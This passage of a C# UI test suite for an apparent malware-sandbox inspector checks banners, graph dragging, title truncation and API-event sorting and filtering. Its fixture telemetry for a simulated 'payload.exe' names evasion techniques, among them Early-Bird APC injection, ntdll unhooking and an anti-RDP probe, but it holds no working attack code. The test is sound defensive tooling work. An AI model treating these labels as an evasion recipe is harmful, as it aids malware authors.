            viewModel.Inspector.SelectSandboxById(ReviewSandboxId);
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);

            Assert.True(viewModel.Inspector.IsSelectedAgentUnresponsive);
            Assert.True(viewModel.Inspector.ShowAgentUnresponsiveBanner);
            Assert.False(viewModel.Inspector.ShowMonitoringDisabledBanner);
            Assert.True(viewModel.Inspector.HasExtractableFiles);
            Assert.False(viewModel.Inspector.CanExtractAllArtifacts);
            Assert.Single(viewModel.Inspector.PagedProcesses);

            viewModel.Inspector.SelectProcessRowCommand.Execute(viewModel.Inspector.PagedProcesses[0]);
            PumpUi(window);
            Assert.NotNull(viewModel.Inspector.SelectedDetail);
            Assert.True(viewModel.Inspector.SelectedDetail.CanDumpMemory);
            Assert.False(viewModel.Inspector.CanDumpSelectedProcess);

            // Flip persistent sandbox to restarted & healthy with a second process (keeping LastSequence identical to verify summary-diff reload!).
            RunningSandboxInfo restartedHealthy = unresponsivePersistent with
            {
                ComputeSystemId = "vm-review-restarted",
                AgentHealth = GuestAgentHealth.Healthy,
                IsTelemetryEnabled = true,
            };
            backend.SetRunningSandboxes([restartedHealthy, unresponsiveTemporary]);

            var restartedChildProcess = new TelemetryProcessRecord(
                ProcessId: 2048,
                ParentProcessId: 1001,
                ImageName: "7zG.exe",
                ImagePath: @"C:\Program Files\7-Zip\7zG.exe",
                CommandLine: "\"C:\\Program Files\\7-Zip\\7zG.exe\" x archive.7z",
                StartedAtUtc: now.AddSeconds(-5),
                ExitedAtUtc: null,
                ExitCode: null,
                IsAlive: true,
                IsTrackedRoot: false,
                Source: TelemetrySource.LiveKernel,
                ProcessStartKey: 2048002);

            backend.SetTelemetry(
                ReviewSandboxId,
                initialTelemetry with
                {
                    Processes = [initialProcess, restartedChildProcess],
                    IsMonitoringEnabled = true,
                    AgentHealth = GuestAgentHealth.Healthy,
                });

            int pageQueriesBeforeReload = backend.SentRequests.Count(
                static r => r.Command == IpcCommands.QuerySandboxTelemetryPage);

            await viewModel.RefreshStateAsync();
            PumpUi(window);

            int pageQueriesAfterReload = backend.SentRequests.Count(
                static r => r.Command == IpcCommands.QuerySandboxTelemetryPage);

            Assert.True(pageQueriesAfterReload > pageQueriesBeforeReload);
            Assert.False(viewModel.Inspector.IsSelectedAgentUnresponsive);
            Assert.False(viewModel.Inspector.ShowAgentUnresponsiveBanner);
            Assert.True(viewModel.Inspector.CanExtractAllArtifacts);
            Assert.True(viewModel.Inspector.CanDumpSelectedProcess);
            Assert.Equal(2, viewModel.Inspector.PagedProcesses.Count);
            Assert.Contains(viewModel.Inspector.PagedProcesses, static p => p.ProcessId == 2048);
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task BehaviorGraphDragDoesNotOpenDrawerAndLongSandboxTitlesTruncateResponsivelyWithoutOverflow()
    {
        const string UltraLongSandboxId = "sbx-ultra-long-title";
        const string UltraLongSandboxName = "UltraLongEnterpriseInstaller_sublime_text_build_4215_x64_setup_production_candidate_2026.exe";

        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        DateTimeOffset now = DateTimeOffset.UtcNow;
        SandvisorStateDocument seed = CreateSeedState("en-US");
        SandboxProfile templateBase = seed.Sandboxes[0];
        var ultraLongSandbox = templateBase with
        {
            Id = UltraLongSandboxId,
            Name = UltraLongSandboxName,
            LifecycleMode = LifecycleMode.Persistent,
            PinnedOnHome = true,
            LastUsedAtUtc = now.AddSeconds(5),
        };
        SandvisorStateDocument stateWithLongTitle = seed with
        {
            Sandboxes = [ultraLongSandbox, .. seed.Sandboxes],
        };

        List<RunningSandboxInfo> running = CreateSeedRunning();
        running.Insert(0, new RunningSandboxInfo(
            UltraLongSandboxId,
            "vm-ultra-long",
            UltraLongSandboxName,
            LifecycleMode.Persistent,
            SandboxInstanceState.Running,
            ActiveWindowCount: 3,
            ActiveProcessCount: 5,
            LocalRdpTunnelPort: 54099,
            BorderAccentHex: "#0066CC",
            GuestUsername: SandvisorConstants.DefaultGuestUsername,
            ProtectedPasswordBase64: null,
            StartedAtUtc: now));

        var backend = new RecordingBackendClient(stateWithLongTitle, running);
        backend.SetTelemetry(
            UltraLongSandboxId,
            CreateRichTelemetrySnapshot(UltraLongSandboxId, UltraLongSandboxName, isRunning: true));
        backend.SetTelemetry(
            ReviewSandboxId,
            CreateRichTelemetrySnapshot(ReviewSandboxId, "7-Zip Review Lab", isRunning: true));

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // =========================================================================
            // 1. BehaviorGraphCanvas: Dragging a node MUST NOT open the detail drawer;
            //    genuine click (<= 4px jitter) MUST open the detail drawer.
            // =========================================================================
            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(viewModel.Inspector.SelectedSandbox);
            await viewModel.Inspector.RefreshTelemetryAsync();
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);

            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            BehaviorGraphCanvas graphCanvas = FindSingleDescendant<BehaviorGraphCanvas>(inspectorView);
            Assert.NotNull(graphCanvas.Graph);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.Null(viewModel.Inspector.SelectedDetail);
            Assert.Null(graphCanvas.SelectedNodeId);

            BehaviorGraphNode targetNode = graphCanvas.Graph.Nodes.First(
                n => n.Kind == BehaviorGraphNodeKind.Process && n.IsRoot);
            Point? canvasOrigin = graphCanvas.TranslatePoint(new Point(0, 0), window);
            Assert.NotNull(canvasOrigin);

            Point initialBase = targetNode.BasePosition;
            Point dragStartScreen = canvasOrigin.Value + graphCanvas.WorldToScreen(targetNode.CurrentPosition);
            Point dragEndScreen = dragStartScreen + new Point(32, 18);

            // Real pointer drag: press -> move (+32, +18) -> release.
            window.MouseDown(dragStartScreen, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.Null(viewModel.Inspector.SelectedDetail);
            Assert.Null(graphCanvas.SelectedNodeId);

            window.MouseMove(dragEndScreen, RawInputModifiers.None);
            PumpUi(window);
            Assert.True(targetNode.HasUserPosition);
            Assert.InRange(targetNode.BasePosition.X, initialBase.X + 25.0, initialBase.X + 39.0);
            Assert.InRange(targetNode.BasePosition.Y, initialBase.Y + 11.0, initialBase.Y + 25.0);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.Null(viewModel.Inspector.SelectedDetail);

            window.MouseUp(dragEndScreen, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.Null(viewModel.Inspector.SelectedDetail);
            Assert.Null(graphCanvas.SelectedNodeId);

            // Genuine click with small hand jitter (+1, +1) inside the 4px drag threshold opens drawer on release.
            Point clickStartScreen = canvasOrigin.Value + graphCanvas.WorldToScreen(targetNode.CurrentPosition);
            Point clickReleaseScreen = clickStartScreen + new Point(1, 1);

            window.MouseDown(clickStartScreen, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);

            window.MouseMove(clickReleaseScreen, RawInputModifiers.None);
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);

            window.MouseUp(clickReleaseScreen, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.NotNull(viewModel.Inspector.SelectedDetail);
            Assert.Equal(targetNode.Id, graphCanvas.SelectedNodeId);

            // Clicking the dimmed workspace scrim behind the B+C overlay sheet closes the drawer cleanly.
            Border? overlayScrim = inspectorView.FindControl<Border>("InspectorDetailOverlayScrim");
            Assert.NotNull(overlayScrim);
            Assert.True(overlayScrim.IsVisible);
            Point? scrimOrigin = overlayScrim.TranslatePoint(new Point(24, 24), window);
            Assert.NotNull(scrimOrigin);
            window.MouseDown(scrimOrigin.Value, MouseButton.Left, RawInputModifiers.None);
            window.MouseUp(scrimOrigin.Value, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);

            // Dragging another node after closing the overlay sheet moves its BasePosition without opening the drawer.
            BehaviorGraphNode? secondaryNode = graphCanvas.Graph.Nodes.FirstOrDefault(
                n => !ReferenceEquals(n, targetNode)
                    && n.CurrentPosition.Y > 90.0
                    && n.CurrentPosition.X > 40.0
                    && n.CurrentPosition.X < graphCanvas.Bounds.Width - 60.0);
            Assert.NotNull(secondaryNode);
            Point secondaryInitialBase = secondaryNode.BasePosition;
            Point secondaryStart = canvasOrigin.Value + graphCanvas.WorldToScreen(secondaryNode.CurrentPosition);
            Point secondaryEnd = secondaryStart + new Point(26, 14);
            window.MouseDown(secondaryStart, MouseButton.Left, RawInputModifiers.None);
            window.MouseMove(secondaryEnd, RawInputModifiers.None);
            window.MouseUp(secondaryEnd, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);
            Assert.True(secondaryNode.HasUserPosition);
            Assert.True(
                Math.Abs(secondaryNode.BasePosition.X - secondaryInitialBase.X) > 10.0
                || Math.Abs(secondaryNode.BasePosition.Y - secondaryInitialBase.Y) > 5.0,
                $"Expected secondary node to move during drag (before={secondaryInitialBase}, after={secondaryNode.BasePosition}).");
            Assert.False(viewModel.Inspector.HasDetailDrawer);

            // =========================================================================
            // 2. Responsive Long-Title Truncation & Zero-Overflow Bounds Verification
            // =========================================================================
            viewModel.NavigateSandboxesCommand.Execute(null);
            SandboxListItemViewModel longItem = Assert.Single(
                viewModel.Sandboxes.Sandboxes,
                s => s.Id == UltraLongSandboxId);
            SandboxListItemViewModel shortItem = Assert.Single(
                viewModel.Sandboxes.Sandboxes,
                s => s.Id == DevSandboxId);

            viewModel.Sandboxes.SelectedSandboxItem = longItem;
            PumpUi(window);

            SandboxesView sandboxesView = FindSingleDescendant<SandboxesView>(window);
            InlineEditableTitle? headerTitle = sandboxesView.FindControl<InlineEditableTitle>("SelectedSandboxHeaderTitle");
            Panel? headerStatusPanel = sandboxesView.FindControl<Panel>("SelectedSandboxHeaderStatusPanel");
            TextBlock? headerStatusNormal = sandboxesView.FindControl<TextBlock>("SelectedSandboxHeaderStatusNormal");
            StackPanel? headerActions = sandboxesView.FindControl<StackPanel>("SelectedSandboxHeaderActions");
            Assert.NotNull(headerTitle);
            Assert.NotNull(headerStatusPanel);
            Assert.NotNull(headerStatusNormal);
            Assert.NotNull(headerActions);
            Assert.Equal(Avalonia.Media.TextTrimming.CharacterEllipsis, headerTitle.TextTrimming);
            Assert.True(headerStatusNormal.IsVisible);

            static void AssertSandboxesHeaderZeroOverflow(
                SandboxesView view,
                InlineEditableTitle title,
                Panel statusPanel,
                StackPanel actions,
                double minTitleWidth,
                string viewportLabel)
            {
                Point? titleRight = title.TranslatePoint(new Point(title.Bounds.Width, 0), view);
                Point? statusLeft = statusPanel.TranslatePoint(new Point(0, 0), view);
                Point? statusRight = statusPanel.TranslatePoint(new Point(statusPanel.Bounds.Width, 0), view);
                Point? actionsLeft = actions.TranslatePoint(new Point(0, 0), view);
                Point? actionsRight = actions.TranslatePoint(new Point(actions.Bounds.Width, 0), view);

                Assert.NotNull(titleRight);
                Assert.NotNull(statusLeft);
                Assert.NotNull(statusRight);
                Assert.NotNull(actionsLeft);
                Assert.NotNull(actionsRight);

                Assert.True(
                    title.Bounds.Width >= minTitleWidth,
                    $"[{viewportLabel}] Expected visible header title width >= {minTitleWidth}, got {title.Bounds.Width:F1} (titleRight={titleRight.Value.X:F1}, statusLeft={statusLeft.Value.X:F1}, statusRight={statusRight.Value.X:F1}, actionsLeft={actionsLeft.Value.X:F1}, actionsRight={actionsRight.Value.X:F1}, viewWidth={view.Bounds.Width:F1}).");
                Assert.True(
                    titleRight.Value.X <= statusLeft.Value.X + 0.5,
                    $"[{viewportLabel}] Header title ({titleRight.Value.X:F1}) overlapped status panel ({statusLeft.Value.X:F1}).");
                Assert.True(
                    titleRight.Value.X <= actionsLeft.Value.X + 0.5,
                    $"[{viewportLabel}] Header title ({titleRight.Value.X:F1}) overlapped actions ({actionsLeft.Value.X:F1}).");
                Assert.True(
                    statusRight.Value.X <= actionsLeft.Value.X + 0.5,
                    $"[{viewportLabel}] Header status ({statusRight.Value.X:F1}) overlapped actions ({actionsLeft.Value.X:F1}).");
                Assert.True(
                    actionsRight.Value.X <= view.Bounds.Width + 0.5,
                    $"[{viewportLabel}] Header actions ({actionsRight.Value.X:F1}) clipped past SandboxesView width ({view.Bounds.Width:F1}).");
            }

            // 2a. SandboxesView at 1160x700 with ultra-long title.
            AssertSandboxesHeaderZeroOverflow(sandboxesView, headerTitle, headerStatusPanel, headerActions, minTitleWidth: 80.0, "1160x700");
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "ui-fix-sandboxes-long-title.png");

            // 2b. Short title hugs status text tightly (does NOT push status to the far right edge).
            viewModel.Sandboxes.SelectedSandboxItem = shortItem;
            PumpUi(window);
            Point? shortTitleRight = headerTitle.TranslatePoint(new Point(headerTitle.Bounds.Width, 0), sandboxesView);
            Point? shortStatusLeft = headerStatusPanel.TranslatePoint(new Point(0, 0), sandboxesView);
            Assert.NotNull(shortTitleRight);
            Assert.NotNull(shortStatusLeft);
            double shortGap = shortStatusLeft.Value.X - shortTitleRight.Value.X;
            Assert.InRange(shortGap, 4.0, 18.0);

            // 2c. SandboxesView at compact 820x560 with ultra-long title:
            //     first verify zero overlap even with both rails expanded, then collapse the list rail
            //     (the intended compact-width workspace mode) and verify crisp truncated title + zero clipping.
            viewModel.Sandboxes.SelectedSandboxItem = longItem;
            window.Width = 820;
            window.Height = 560;
            PumpUi(window);

            AssertSandboxesHeaderZeroOverflow(sandboxesView, headerTitle, headerStatusPanel, headerActions, minTitleWidth: 0.0, "820x560-expanded-rails");

            // Also verify wide status text ("Running, agent unresponsive") never overlaps action buttons at 820x560 or 920x600.
            RunningSandboxInfo originalLongRunning = running[0];
            backend.SetRunningSandboxes([originalLongRunning with { AgentHealth = GuestAgentHealth.Unresponsive }, .. running.Skip(1)]);
            await viewModel.RefreshStateAsync();
            PumpUi(window);
            AssertSandboxesHeaderZeroOverflow(sandboxesView, headerTitle, headerStatusPanel, headerActions, minTitleWidth: 0.0, "820x560-unresponsive-status");

            window.Width = 920;
            window.Height = 600;
            PumpUi(window);
            AssertSandboxesHeaderZeroOverflow(sandboxesView, headerTitle, headerStatusPanel, headerActions, minTitleWidth: 0.0, "920x600-unresponsive-status");

            backend.SetRunningSandboxes(running);
            await viewModel.RefreshStateAsync();
            window.Width = 820;
            window.Height = 560;
            PumpUi(window);

            viewModel.Sandboxes.ToggleSandboxListCommand.Execute(null);
            PumpUi(window);
            Thread.Sleep(240);
            AvaloniaHeadlessPlatform.ForceRenderTimerTick(2);
            PumpUi(window);

            AssertSandboxesHeaderZeroOverflow(sandboxesView, headerTitle, headerStatusPanel, headerActions, minTitleWidth: 120.0, "820x560-compact");
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "ui-fix-sandboxes-compact-820.png", minWidth: 780, minHeight: 500);

            viewModel.Sandboxes.ToggleSandboxListCommand.Execute(null);
            PumpUi(window);
            Thread.Sleep(240);
            AvaloniaHeadlessPlatform.ForceRenderTimerTick(2);
            PumpUi(window);

            // 2d. HomeView at 1160x700 with ultra-long sandbox row.
            window.Width = 1160;
            window.Height = 700;
            viewModel.NavigateHomeCommand.Execute(null);
            PumpUi(window);

            HomeView homeView = FindSingleDescendant<HomeView>(window);
            Border longHomeRow = Assert.Single(
                homeView.GetVisualDescendants().OfType<Border>(),
                b => b.IsEffectivelyVisible
                    && b.Classes.Contains("SandboxRow")
                    && b.DataContext is HomeSandboxRowViewModel rowVm
                    && string.Equals(rowVm.SandboxId, UltraLongSandboxId, StringComparison.Ordinal));

            Grid rowGrid = Assert.IsType<Grid>(longHomeRow.Child);
            TextBlock rowTitle = Assert.Single(
                longHomeRow.GetVisualDescendants().OfType<TextBlock>(),
                tb => tb.Classes.Contains("RowName"));
            Panel rowRightPanel = Assert.Single(
                rowGrid.Children.OfType<Panel>(),
                p => Grid.GetColumn(p) == 1);

            Assert.Equal(Avalonia.Media.TextTrimming.CharacterEllipsis, rowTitle.TextTrimming);

            Point? rowTitleRight = rowTitle.TranslatePoint(new Point(rowTitle.Bounds.Width, 0), longHomeRow);
            Point? rowRightLeft = rowRightPanel.TranslatePoint(new Point(0, 0), longHomeRow);
            Point? rowRightEnd = rowRightPanel.TranslatePoint(new Point(rowRightPanel.Bounds.Width, 0), longHomeRow);
            Assert.NotNull(rowTitleRight);
            Assert.NotNull(rowRightLeft);
            Assert.NotNull(rowRightEnd);

            Assert.True(
                rowTitle.Bounds.Width >= 100.0,
                $"Expected HomeView row title width >= 100, got {rowTitle.Bounds.Width:F1}.");
            Assert.True(
                rowTitleRight.Value.X <= rowRightLeft.Value.X + 0.5,
                $"HomeView row title ({rowTitleRight.Value.X:F1}) overlapped right actions panel ({rowRightLeft.Value.X:F1}).");
            Assert.True(
                rowRightEnd.Value.X <= longHomeRow.Bounds.Width + 0.5,
                $"HomeView row actions ({rowRightEnd.Value.X:F1}) clipped past row width ({longHomeRow.Bounds.Width:F1}).");

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "ui-fix-home-long-title.png");

            // 2e. HomeView at compact 820x560 forces active ellipsis truncation without overlapping right actions.
            window.Width = 820;
            window.Height = 560;
            PumpUi(window);

            Point? compactRowTitleRight = rowTitle.TranslatePoint(new Point(rowTitle.Bounds.Width, 0), longHomeRow);
            Point? compactRowRightLeft = rowRightPanel.TranslatePoint(new Point(0, 0), longHomeRow);
            Point? compactRowRightEnd = rowRightPanel.TranslatePoint(new Point(rowRightPanel.Bounds.Width, 0), longHomeRow);
            Assert.NotNull(compactRowTitleRight);
            Assert.NotNull(compactRowRightLeft);
            Assert.NotNull(compactRowRightEnd);

            Assert.True(
                rowTitle.Bounds.Width >= 100.0 && rowTitle.Bounds.Width < 460.0,
                $"Expected compact HomeView row title to actively truncate within [100, 460), got {rowTitle.Bounds.Width:F1}.");
            Assert.True(
                compactRowTitleRight.Value.X <= compactRowRightLeft.Value.X - 10.0,
                $"Compact HomeView row title ({compactRowTitleRight.Value.X:F1}) did not leave breathing margin before right panel ({compactRowRightLeft.Value.X:F1}).");
            Assert.True(
                compactRowRightEnd.Value.X <= longHomeRow.Bounds.Width + 0.5,
                $"Compact HomeView row actions ({compactRowRightEnd.Value.X:F1}) clipped past row width ({longHomeRow.Bounds.Width:F1}).");
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task InspectorApiTabRendersSortsFiltersOpensDetailDrawerSwitchesLanguageAndCapturesScreenshots()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
        global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);

        DateTimeOffset t0 = new(2026, 12, 20, 14, 22, 10, TimeSpan.Zero);
        SandvisorStateDocument seedState = CreateSeedState(SandvisorLocalizer.EnglishLanguageCode);
        List<RunningSandboxInfo> seedRunning = CreateSeedRunning();

        var backend = new RecordingBackendClient(seedState, seedRunning);
        backend.SetTelemetry(
            ReviewSandboxId,
            new SandboxTelemetrySnapshot(
                SandboxId: ReviewSandboxId,
                SandboxName: "7-Zip Review Lab",
                IsRunning: true,
                CanOfflineScan: false,
                HasOfflineScan: false,
                LastOfflineScanUtc: null,
                Processes:
                [
                    new TelemetryProcessRecord(
                        ProcessId: 3180,
                        ParentProcessId: 400,
                        ImageName: "payload.exe",
                        ImagePath: @"C:\Users\admin\Downloads\payload.exe",
                        CommandLine: "\"C:\\Users\\admin\\Downloads\\payload.exe\" --stage",
                        StartedAtUtc: t0,
                        IsAlive: true,
                        IsTrackedRoot: true,
                        ProcessStartKey: 55101ul),
                    new TelemetryProcessRecord(
                        ProcessId: 4812,
                        ParentProcessId: 3180,
                        ImageName: "helper.exe",
                        ImagePath: @"C:\Users\admin\AppData\Local\Temp\helper.exe",
                        CommandLine: "helper.exe --probe",
                        StartedAtUtc: t0.AddSeconds(2),
                        IsAlive: true,
                        IsTrackedRoot: false,
                        ProcessStartKey: 55102ul,
                        ParentProcessStartKey: 55101ul),
                ],
                Files: [],
                Registry: [],
                Network: [],
                LastSequence: 106,
                ApiEvents:
                [
                    new TelemetryApiEvent(
                        Sequence: 101,
                        TimestampUtc: t0.AddSeconds(1),
                        ApiId: 0x0514u,
                        Category: "CryptoTls",
                        ApiName: "SSL_write",
                        ModuleName: "libssl",
                        ArgumentsSummary: "POST /api/v2/checkin HTTP/1.1 Host: api.sandvisor.test",
                        ReturnStatus: "0x0000012A",
                        ProcessName: "payload.exe",
                        ProcessId: 3180,
                        ThreadId: 3184,
                        ProcessStartKey: 55101ul,
                        CallerTrustTier: 1u,
                        CallerModule: "RVA+0x14A20",
                        Flags: 0x0080u,
                        Detail: "SNI=api.sandvisor.test; plaintext_bytes=298",
                        Source: TelemetrySource.UserApiHook),
                    new TelemetryApiEvent(
                        Sequence: 102,
                        TimestampUtc: t0.AddSeconds(2),
                        ApiId: 0x0503u,
                        Category: "CryptoTls",
                        ApiName: "BCryptDeriveKey",
                        ModuleName: "bcrypt.dll",
                        ArgumentsSummary: "KDF=TLS1_3_HANDSHAKE_TRAFFIC_SECRET (32 B)",
                        ReturnStatus: "0x00000000",
                        ProcessName: "payload.exe",
                        ProcessId: 3180,
                        ThreadId: 3184,
                        ProcessStartKey: 55101ul,
                        CallerTrustTier: 1u,
                        CallerModule: "RVA+0x08910",
                        Flags: 0x0080u,
                        Detail: "ClientRandom=4f9c2810a7e4b2c1d8f30519",
                        Source: TelemetrySource.UserApiHook),
                    new TelemetryApiEvent(
                        Sequence: 103,
                        TimestampUtc: t0.AddSeconds(3),
                        ApiId: 0x0405u,
                        Category: "Memory",
                        ApiName: "NtProtectVirtualMemory",
                        ModuleName: "ntdll.dll",
                        ArgumentsSummary: "base=0x0000021A00400000 size=0x10000 PAGE_READWRITE -> PAGE_EXECUTE_READ",
                        ReturnStatus: "0x00000000",
                        ProcessName: "payload.exe",
                        ProcessId: 3180,
                        ThreadId: 3188,
                        ProcessStartKey: 55101ul,
                        CallerTrustTier: 2u,
                        CallerModule: "<unbacked>",
                        Flags: 0x0100u,
                        Detail: "Unpacked MZ PE payload extracted (mem_pid3180_rw2rx_0x21A00400000_1.pe.bin)",
                        Source: TelemetrySource.UserApiHook),
                    new TelemetryApiEvent(
                        Sequence: 104,
                        TimestampUtc: t0.AddSeconds(4),
                        ApiId: 0x080Eu,
                        Category: "AntiEvasion",
                        ApiName: "GetSystemMetrics",
                        ModuleName: "user32.dll",
                        ArgumentsSummary: "index=SM_REMOTESESSION (0x1000)",
                        ReturnStatus: "0x00000001",
                        ProcessName: "payload.exe",
                        ProcessId: 3180,
                        ThreadId: 3184,
                        ProcessStartKey: 55101ul,
                        CallerTrustTier: 1u,
                        CallerModule: "RVA+0x03F00",
                        Flags: 0x0001u,
                        Detail: "Anti-RDP remote session probe",
                        Source: TelemetrySource.UserApiHook),
                    new TelemetryApiEvent(
                        Sequence: 105,
                        TimestampUtc: t0.AddSeconds(5),
                        ApiId: 0x0101u,
                        Category: "Process",
                        ApiName: "NtCreateUserProcess",
                        ModuleName: "ntdll.dll",
                        ArgumentsSummary: @"C:\Users\admin\AppData\Local\Temp\helper.exe --probe",
                        ReturnStatus: "0x00000000",
                        ProcessName: "payload.exe",
                        ProcessId: 3180,
                        ThreadId: 3184,
                        ProcessStartKey: 55101ul,
                        CallerTrustTier: 1u,
                        CallerModule: "RVA+0x02A18",
                        Flags: 0x0008u,
                        Detail: "Child PID 4812 hooked via Early-Bird APC",
                        Source: TelemetrySource.UserApiHook),
                    new TelemetryApiEvent(
                        Sequence: 106,
                        TimestampUtc: t0.AddSeconds(6),
                        ApiId: 0x0903u,
                        Category: "Integrity",
                        ApiName: "NtOpenSection",
                        ModuleName: "ntdll.dll",
                        ArgumentsSummary: @"\KnownDlls\ntdll.dll (SECTION_QUERY)",
                        ReturnStatus: "0xC0000022",
                        ProcessName: "helper.exe",
                        ProcessId: 4812,
                        ThreadId: 4816,
                        ProcessStartKey: 55102ul,
                        CallerTrustTier: 2u,
                        CallerModule: "<unbacked>",
                        Flags: 0x0004u,
                        Detail: "Potential ntdll.dll unhooking remap attempt",
                        Source: TelemetrySource.UserApiHook),
                ]));

        using var rail = new RecordingRailSessionController();
        var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: true, enableBackgroundPolling: false);
        string? captureDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        try
        {
            window.Width = 1160;
            window.Height = 700;
            window.Show();
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // 1. Navigate to Inspector, open Level 2 detail view for the sandbox, and select the API tab.
            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(viewModel.Inspector.SelectedSandbox);
            await viewModel.Inspector.RefreshTelemetryAsync();
            viewModel.Inspector.SelectTabApiCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.True(viewModel.Inspector.IsTabApi);
            Assert.Equal(6, viewModel.Inspector.PagedApiEvents.Count);
            Assert.True(viewModel.Inspector.HasPagedApiEvents);
            Assert.False(viewModel.Inspector.HasDetailDrawer);

            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            InspectorEventsView eventsView = FindSingleDescendant<InspectorEventsView>(inspectorView);
            InspectorEventsApiTableView apiTableView = FindSingleDescendant<InspectorEventsApiTableView>(eventsView);
            ListBox apiItemsControl = Assert.IsAssignableFrom<ListBox>(apiTableView.FindControl<ListBox>("ApiItemsList"));
            Assert.True(apiItemsControl.IsVisible);
            List<Border> renderedRows = apiItemsControl
                .GetVisualDescendants()
                .OfType<Border>()
                .Where(b => b.Classes.Contains("InspectorRow"))
                .ToList();
            Assert.Equal(6, renderedRows.Count);

            InspectorApiRow unbackedRow = Assert.Single(
                viewModel.Inspector.PagedApiEvents,
                r => r.ApiName == "NtProtectVirtualMemory");
            Assert.True(unbackedRow.IsSuspiciousCaller);
            Assert.True(unbackedRow.IsWarnResult);
            Assert.False(unbackedRow.IsNormalResult);

            InspectorApiRow failedRow = Assert.Single(
                viewModel.Inspector.PagedApiEvents,
                r => r.ApiName == "NtOpenSection");
            Assert.True(failedRow.IsFailedResult);
            Assert.True(failedRow.IsWarnResult);

            // Capture Light & Dark table-only screenshots (drawer closed).
            if (!string.IsNullOrWhiteSpace(captureDir))
            {
                viewModel.Notifications.Clear();
                CaptureIfRequested(window, captureDir, "inspector-api-table-en-light.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
                PumpUi(window);
                CaptureIfRequested(window, captureDir, "inspector-api-table-en-dark.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
                PumpUi(window);
            }

            // 2. Column sort (ApiName ascending & descending, Category ascending).
            viewModel.Inspector.SortApiByCommand.Execute("ApiName");
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsApiSortName);
            Assert.False(viewModel.Inspector.ApiSortDescending);
            Assert.Equal("BCryptDeriveKey", viewModel.Inspector.PagedApiEvents[0].ApiName);
            Assert.Equal("SSL_write", viewModel.Inspector.PagedApiEvents[^1].ApiName);

            viewModel.Inspector.SortApiByCommand.Execute("ApiName");
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.ApiSortDescending);
            Assert.Equal("SSL_write", viewModel.Inspector.PagedApiEvents[0].ApiName);

            viewModel.Inspector.SortApiByCommand.Execute("Timestamp");
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            // 3. Search box filtering.
            viewModel.Inspector.ApiSearchText = "SSL_write";
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            InspectorApiRow onlySslWrite = Assert.Single(viewModel.Inspector.PagedApiEvents);
            Assert.Equal("SSL_write", onlySslWrite.ApiName);

            viewModel.Inspector.ApiSearchText = string.Empty;
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(6, viewModel.Inspector.PagedApiEvents.Count);

            // 4. Filter presets (UnbackedCaller & CryptoTls) via Global Filter Dialog.
            viewModel.Inspector.OpenGlobalFilterDialogCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsFilterDialogOpen);
            InspectorFilterPresetItem unbackedPreset = Assert.Single(
                viewModel.Inspector.ActiveTabPresets,
                p => string.Equals(p.Key, "UnbackedCaller", StringComparison.Ordinal));
            viewModel.Inspector.ApplyFilterPresetCommand.Execute(unbackedPreset);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(2, viewModel.Inspector.PagedApiEvents.Count);
            Assert.All(viewModel.Inspector.PagedApiEvents, r => Assert.Equal(2u, r.CallerTrustTier));
            Assert.Single(viewModel.Inspector.ActiveTabFilterChips);

